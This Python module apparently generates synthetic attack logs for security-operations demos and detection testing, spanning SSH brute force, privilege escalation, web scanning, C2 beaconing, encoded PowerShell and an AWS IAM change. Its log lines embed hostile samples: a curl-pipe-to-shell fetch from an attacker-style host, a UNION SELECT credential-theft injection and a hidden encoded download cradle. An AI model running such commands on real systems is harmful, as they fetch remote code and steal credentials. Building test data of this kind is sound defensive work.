"""Realistic multi-stage cyberattack log generator for SOC demos and testing."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone


def generate_demo_logs(base_time: datetime | None = None) -> str:
    """Generate a realistic multi-vector attack log stream (SSH, Sudo, Web, Firewall, Endpoint, CloudTrail)."""
    t0 = (base_time or datetime.now(timezone.utc)).replace(microsecond=0)
    lines: list[str] = []

    def iso(offset_sec: int) -> str:
        return (t0 + timedelta(seconds=offset_sec)).isoformat()

    def clf(offset_sec: int) -> str:
        return (t0 + timedelta(seconds=offset_sec)).strftime("%d/%b/%Y:%H:%M:%S +0000")

    # 1. Stage 1: SSH Brute Force followed by account compromise from known Tor exit (185.220.101.42)
    for idx in range(6):
        lines.append(
            f"{iso(idx * 5)} prod-bastion-01 sshd[4412]: Failed password for invalid user admin from 185.220.101.42 port {51000 + idx} ssh2"
        )
    lines.append(
        f"{iso(40)} prod-bastion-01 sshd[4490]: Accepted password for deploy from 185.220.101.42 port 51099 ssh2"
    )

    # 2. Stage 2: Sudo privilege escalation & persistence
    lines.append(
        f"{iso(55)} prod-bastion-01 sudo[4520]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash -c 'curl -s http://update-cdn-telemetry.xyz/stage2.sh | sh'"
    )
    lines.append(
        f"{iso(62)} prod-bastion-01 useradd[4555]: new user: name=svc_backup, UID=1009, GID=1009"
    )

    # 3. Stage 3: Web Application SQLi / LFI / Vulnerability Scanner Burst (91.92.240.118)
    scanner_paths = [
        "/admin/login.php",
        "/wp-login.php",
        "/.env",
        "/.git/config",
        "/api/v1/debug",
        "/phpmyadmin/",
        "/server-status",
        "/backup.sql",
    ]
    for idx, path in enumerate(scanner_paths):
        lines.append(
            f'91.92.240.118 - - [{clf(70 + idx * 2)}] "GET {path} HTTP/1.1" 404 512 "-" "sqlmap/1.8"'
        )
    lines.append(
        f'91.92.240.118 - - [{clf(90)}] "GET /products?id=1+UNION+SELECT+username,password+FROM+users HTTP/1.1" 500 1024 "-" "Mozilla/5.0"'
    )

    # 4. Stage 4: Network Port Scan + Outbound C2 Beaconing (45.155.205.91)
    for idx, port in enumerate([21, 22, 23, 25, 80, 443, 445, 3389, 8080]):
        lines.append(
            f"{iso(100 + idx)} edge-fw-01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.77 DST=10.0.1.15 PROTO=TCP SPT=60123 DPT={port}"
        )
    lines.append(
        f"{iso(115)} edge-fw-01 kernel: [UFW AUDIT] IN= OUT=eth0 SRC=10.0.1.15 DST=45.155.205.91 PROTO=TCP SPT=49812 DPT=4444"
    )

    # 5. Stage 5: Endpoint PowerShell Encoded Execution (JSON)
    lines.append(
        '{"UtcTime": "' + iso(125) + '", "EventID": 1, "Computer": "FIN-WS-042", "User": "CORP\\\\jdoe", '
        '"Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", '
        '"CommandLine": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", '
        '"SourceIp": "45.155.205.91"}'
    )

    # 6. Stage 6: AWS CloudTrail IAM Privilege Escalation (JSON)
    lines.append(
        '{"eventTime": "' + iso(135) + '", "eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy", '
        '"awsRegion": "us-east-1", "sourceIPAddress": "198.51.100.77", '
        '"userIdentity": {"type": "IAMUser", "userName": "ci-deploy-bot"}, '
        '"userAgent": "aws-cli/2.15.0"}'
    )

    # 7. Benign background noise (should NOT trigger alerts)
    lines.append(
        f"{iso(140)} prod-web-02 sshd[5001]: Accepted publickey for ops from 10.0.0.1 port 44120 ssh2"
    )
    lines.append(
        f'10.0.0.1 - ops [{clf(145)}] "GET /healthz HTTP/1.1" 200 15 "-" "kube-probe/1.29"'
    )

    return "\n".join(lines) + "\n"
